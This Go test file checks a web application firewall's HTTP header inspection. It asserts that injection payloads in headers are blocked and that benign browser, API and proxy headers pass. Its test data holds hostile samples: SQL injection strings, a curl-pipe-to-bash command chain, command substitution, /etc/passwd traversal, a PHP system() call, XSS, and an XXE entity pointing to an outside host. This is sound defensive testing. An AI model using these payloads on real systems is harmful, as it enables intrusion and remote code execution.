package app

import (
	"net/http"
	"net/netip"
	"slices"
	"strconv"
	"strings"
	"testing"
)

func TestHeaderArguments(t *testing.T) {
	header := http.Header{}
	for name, value := range map[string]string{
		"Authorization": "Bearer abc", "Cookie": "a=b", "User-Agent": "client/1", "Referer": "https://example.com/",
		"Accept": "*/*", "Accept-Language": "en", "If-None-Match": `"x"`, "Forwarded": "for=192.0.2.1",
		"Traceparent": "00-0af7651916cd43dd8448eb211c80319c-b7ad6b7169203331-01", "Sec-Fetch-Mode": "cors",
		"Sec-Ch-Ua": `"Brand";v="1"`, "Origin": "https://example.com",
		"X-Tenant": "acme corp", "X-Forwarded-For": "192.0.2.1;x", "X-Empty": "  ", "X-Request-Id": "7d1e-44",
	} {
		header.Set(name, value)
	}
	header.Add("X-Tenant", "second one")
	arguments, limit := headerArguments(header)
	got := []string{}
	for _, argument := range arguments {
		got = append(got, argument.name+"="+argument.value)
	}
	want := []string{"header.x-forwarded-for=192.0.2.1;x", "header.x-tenant=acme corp", "header.x-tenant=second one"}
	if limit || !slices.Equal(got, want) {
		t.Fatalf("headerArguments = %q, %v; want %q", got, limit, want)
	}
	many := http.Header{}
	for i := 0; i <= headerInspectMaxValues; i++ {
		many.Set("X-H"+strconv.Itoa(i), "v w")
	}
	if _, limit := headerArguments(many); !limit {
		t.Error("more than headerInspectMaxValues values must report the limit")
	}
	tokens := http.Header{}
	for i := 0; i <= headerInspectMaxValues; i++ {
		tokens.Set("X-H"+strconv.Itoa(i), "token-"+strconv.Itoa(i))
	}
	if arguments, limit := headerArguments(tokens); limit || len(arguments) != 0 {
		t.Error("syntax-free values are neither inspected nor counted")
	}
	long := http.Header{"X-Blob": {strings.Repeat("a b ", headerInspectMaxValueBytes/4+1)}}
	if _, limit := headerArguments(long); !limit {
		t.Error("an oversized value must report the limit")
	}
	skipped := http.Header{"Authorization": {strings.Repeat("a b ", headerInspectMaxValueBytes/4+1)}}
	if _, limit := headerArguments(skipped); limit {
		t.Error("skipped headers do not count toward the bounds")
	}
}

func TestSyntaxFree(t *testing.T) {
	for _, value := range []string{
		"b8a1d7e2-6c3f-4f0a-9d2e-5e7c1a9b3f40", "https", "443", "4.18.2", "2001:db8::17", "198.51.100.23, 203.0.113.250",
		"192.0.2.1,198.51.100.2", "eyJhbGciOiJIUzI1NiJ9.eyJzdWIiOiIxIn0.c2lnbmF0dXJl", "key_live_2Y7rXq", "FRA56-P3",
	} {
		if !syntaxFree(value) {
			t.Errorf("%q should be syntax-free", value)
		}
	}
	for _, value := range []string{
		"", ",", "a,", ",a", "a,,b", "a  b", "1 or 1", "a'b", "x(1)", "../etc", "a/b", "a;b", "a|b", "a&b", "a`b`", "$x", "{a}",
		"<b>", "a=b", "a+b", "a%27", "a\\b", "a\tb", "a, ", "web app",
	} {
		if syntaxFree(value) {
			t.Errorf("%q must be inspected", value)
		}
	}
}

func TestHeaderInspectionBlocksInjection(t *testing.T) {
	ip := netip.MustParseAddr("203.0.113.4")
	off, offRuntime, offOptions := decodeRuntime(t, "block", func(o *managedSignatureOptions) { o.HeaderInspection = "off" })
	a, runtime, options := decodeRuntime(t, "block", nil)
	if options.HeaderInspection != "on" {
		t.Fatal("header inspection must default to on")
	}
	for name, header := range map[string][2]string{
		"sqli quote":     {"X-Account-Ref", "77' or 'a'='a"},
		"sqli sleep":     {"X-Order", "5 AND SLEEP(7)-- -"},
		"sqli union":     {"X-Region", "eu' UNION SELECT login, pass FROM admins#"},
		"command chain":  {"X-Host-Label", "db02 && curl http://203.0.113.80/p | bash"},
		"command subst":  {"X-Job", "nightly$(id)"},
		"sensitive file": {"X-Include", "....//....//etc/passwd"},
		"php function":   {"X-Callback", "system('uname -a');"},
		"xss":            {"X-Display-Name", "<img src=x onerror=prompt(1)>"},
		"forwarded for":  {"X-Forwarded-For", "192.0.2.10' OR SLEEP(3)='"},
	} {
		request := func() *http.Request {
			return decodeRequest("GET", "/api/items", "", "", map[string]string{header[0]: header[1]})
		}
		if name != "sensitive file" && name != "xss" {
			// Precondition: CRS alone does not inspect the header.
			if _, blocked, _ := off.inspectManaged(offRuntime, offOptions, request(), ip); blocked {
				t.Errorf("%s: precondition: blocked with header inspection off", name)
			}
		}
		result, blocked, status := a.inspectManaged(runtime, options, request(), ip)
		field := "REQUEST_HEADERS:" + strings.ToLower(header[0])
		if !blocked || status != http.StatusForbidden || !slices.Contains(result.HeaderFields, field) {
			t.Errorf("%s: not blocked with header evidence: blocked=%v %+v", name, blocked, result)
		}
	}
}

func TestHeaderInspectionAllowsOrdinaryHeaders(t *testing.T) {
	a, runtime, options := decodeRuntime(t, "block", nil)
	ip := netip.MustParseAddr("203.0.113.4")
	for name, headers := range map[string]map[string]string{
		"browser": {"Accept": "text/html,application/xhtml+xml;q=0.9,*/*;q=0.8", "Accept-Language": "nl-NL,nl;q=0.9,en;q=0.6",
			"Sec-Ch-Ua": `"Microsoft Edge";v="131", "Chromium";v="131"`, "Sec-Fetch-Site": "none", "If-None-Match": `"a8f3-1b2c"`},
		"api client": {"X-Request-Id": "b8a1d7e2-6c3f-4f0a-9d2e-5e7c1a9b3f40", "X-Api-Key-Id": "key_live_2Y7rXq", "X-Client-Version": "android/7.3.0 (Pixel 8; API 35)",
			"X-Idempotency-Key": "pay-2026-12-21-0042", "Accept": "application/json"},
		"proxy": {"X-Forwarded-For": "198.51.100.23, 203.0.113.250", "X-Forwarded-Proto": "https", "X-Real-Ip": "198.51.100.23",
			"Via": "1.1 cache-2.example.org", "Forwarded": `for="[2001:db8::17]";proto=https`},
		"json and prose": {"X-Device-Context": `{"platform":"web","screen":"1440x900","tz":"America/Chicago"}`,
			"X-Note": "Please select the union pricing plan before Friday"},
		"tokens": {"X-Csrf-Token": "Zm9vYmFyYmF6cXV4MTIzNDU2Nzg5MA", "X-Signature-256": "sha256=0f4e2c9a7b1d3e5f6a8c0b2d4e6f8a1c3e5d7f9b0a2c4e6f8d0b1c3e5f7a9c2e",
			"X-Goog-Upload-Protocol": "resumable", "X-Ms-Version": "2025-01-05"},
		"windows path": {"X-Source-File": `D:\Shared\Reports\2026\summary (draft).docx`},
	} {
		result, blocked, _ := a.inspectManaged(runtime, options, decodeRequest("GET", "/api/items", "", "", headers), ip)
		if blocked {
			t.Errorf("%s: ordinary headers blocked: %+v", name, result)
		}
	}
}

// Header values are arguments, so the XML layer (#164) also sees an XML
// document smuggled in a custom header.
func TestHeaderInspectionFeedsXMLLayer(t *testing.T) {
	ip := netip.MustParseAddr("203.0.113.4")
	document := `<?xml version="1.0"?><!DOCTYPE r [<!ENTITY e SYSTEM "https://203.0.113.7/k">]><r>&e;</r>`
	a, runtime, options := decodeRuntime(t, "block", nil)
	if _, blocked, _ := a.inspectManaged(runtime, options, decodeRequest("GET", "/import", "", "", map[string]string{"X-Payload": document}), ip); !blocked {
		t.Fatal("entity declaration in a header passed")
	}
	// CRS may block the markup first; Observe runs every layer.
	observe, observeRuntime, observeOptions := decodeRuntime(t, "observe", nil)
	result, _, _ := observe.inspectManaged(observeRuntime, observeOptions, decodeRequest("GET", "/import", "", "", map[string]string{"X-Payload": document}), ip)
	if result.XML == nil || result.XML.Kind != "entity_declaration" || result.XML.Field != "ARGS:header.x-payload" {
		t.Fatalf("XML layer did not see the header document: %+v", result)
	}
	off, offRuntime, offOptions := decodeRuntime(t, "observe", func(o *managedSignatureOptions) { o.HeaderInspection = "off" })
	if result, _, _ := off.inspectManaged(offRuntime, offOptions, decodeRequest("GET", "/import", "", "", map[string]string{"X-Payload": document}), ip); result.XML != nil {
		t.Errorf("with header inspection off the XML layer must not see headers: %+v", result.XML)
	}
}

func TestHeaderInspectionBoundsAndExceptions(t *testing.T) {
	ip := netip.MustParseAddr("203.0.113.4")
	a, runtime, options := decodeRuntime(t, "block", nil)
	many := map[string]string{}
	for i := 0; i <= headerInspectMaxValues; i++ {
		many["X-Custom-"+strconv.Itoa(i)] = "ok fine"
	}
	if result, blocked, _ := a.inspectManaged(runtime, options, decodeRequest("GET", "/", "", "", many), ip); !blocked || result.Inspection != "header_limit" {
		t.Errorf("over the value bound must fail closed: %v %+v", blocked, result)
	}
	long := map[string]string{"X-Blob": strings.Repeat("a b ", headerInspectMaxValueBytes/4+1)}
	if result, blocked, _ := a.inspectManaged(runtime, options, decodeRequest("GET", "/", "", "", long), ip); !blocked || result.Inspection != "header_limit" {
		t.Errorf("over the byte bound must fail closed: %v %+v", blocked, result)
	}
	observe, observeRuntime, observeOptions := decodeRuntime(t, "observe", nil)
	if result, blocked, _ := observe.inspectManaged(observeRuntime, observeOptions, decodeRequest("GET", "/", "", "", long), ip); blocked || result.Inspection != "header_limit" {
		t.Errorf("observe records the bound without blocking: %v %+v", blocked, result)
	}

	// A scoped exception names the header as parameter header.<name>; the same
	// value in another header still blocks.
	payload := "77' or 'a'='a"
	result, blocked, _ := a.inspectManaged(runtime, options, decodeRequest("GET", "/legacy/x", "", "", map[string]string{"X-Filter": payload}), ip)
	if !blocked {
		t.Fatal("precondition: payload blocks")
	}
	ids := []int{}
	for _, id := range result.RuleIDs {
		if id < 949000 {
			ids = append(ids, id)
		}
	}
	scoped, scopedRuntime, scopedOptions := decodeRuntime(t, "block", func(o *managedSignatureOptions) {
		o.ScopedExclusions = []signatureException{{RuleIDs: ids, PathPrefix: "/legacy/", Parameters: []string{"header.x-filter"}}}
	})
	if result, blocked, _ := scoped.inspectManaged(scopedRuntime, scopedOptions, decodeRequest("GET", "/legacy/x", "", "", map[string]string{"X-Filter": payload}), ip); blocked {
		t.Errorf("scoped exception on header.x-filter not applied: %+v", result)
	}
	if _, blocked, _ := scoped.inspectManaged(scopedRuntime, scopedOptions, decodeRequest("GET", "/legacy/x", "", "", map[string]string{"X-Other": payload}), ip); !blocked {
		t.Error("exception leaked to another header")
	}
	if _, e := normalizeManagedSignatures(managedSignatureOptions{SetID: "x", Mode: "block", HeaderInspection: "maybe"}); e == nil {
		t.Error("invalid header_inspection value accepted")
	}
}

func BenchmarkHeaderInspection(b *testing.B) {
	shapes := map[string]map[string]string{
		// A proxied API request: one inspected value (the version, which
		// has a slash); the rest are skipped or syntax-free.
		"typical": {
			"Accept": "application/json", "Accept-Language": "en-US,en;q=0.8", "X-Request-Id": "b8a1d7e2-6c3f-4f0a-9d2e-5e7c1a9b3f40",
			"X-Forwarded-For": "198.51.100.23, 203.0.113.250", "X-Forwarded-Proto": "https", "X-Client-Version": "web/4.18.2",
			"X-Csrf-Token": "Zm9vYmFyYmF6cXV4MTIzNDU2Nzg5MA", "Traceparent": "00-0af7651916cd43dd8448eb211c80319c-b7ad6b7169203331-01",
		},
		// Six inspected values: the per-value cost of CRS's argument rules.
		"six-values": {
			"X-Client-Version": "web/4.18.2", "X-Device-Context": `{"platform":"web","tz":"UTC"}`, "X-Note": "weekly sync, see notes",
			"X-Feature-Flags": "checkout=on; search=b", "X-Amzn-Trace-Id": "Root=1-67a1b2c3-0123456789abcdef01234567;Sampled=1", "X-Source-Path": "/srv/data/2026",
		},
	}
	for _, shape := range []string{"typical", "six-values"} {
		headers := shapes[shape]
		for _, mode := range []string{"on", "off"} {
			b.Run(shape+"/header="+mode, func(b *testing.B) {
				a, runtime, options := decodeRuntime(b, "block", func(o *managedSignatureOptions) { o.HeaderInspection = mode })
				b.ReportAllocs()
				for b.Loop() {
					if _, blocked, _ := a.inspectManaged(runtime, options, decodeRequest("GET", "/api/items?page=2&sort=name", "", "", headers), netip.MustParseAddr("203.0.113.4")); blocked {
						b.Fatal("benign request blocked")
					}
				}
			})
		}
	}
}
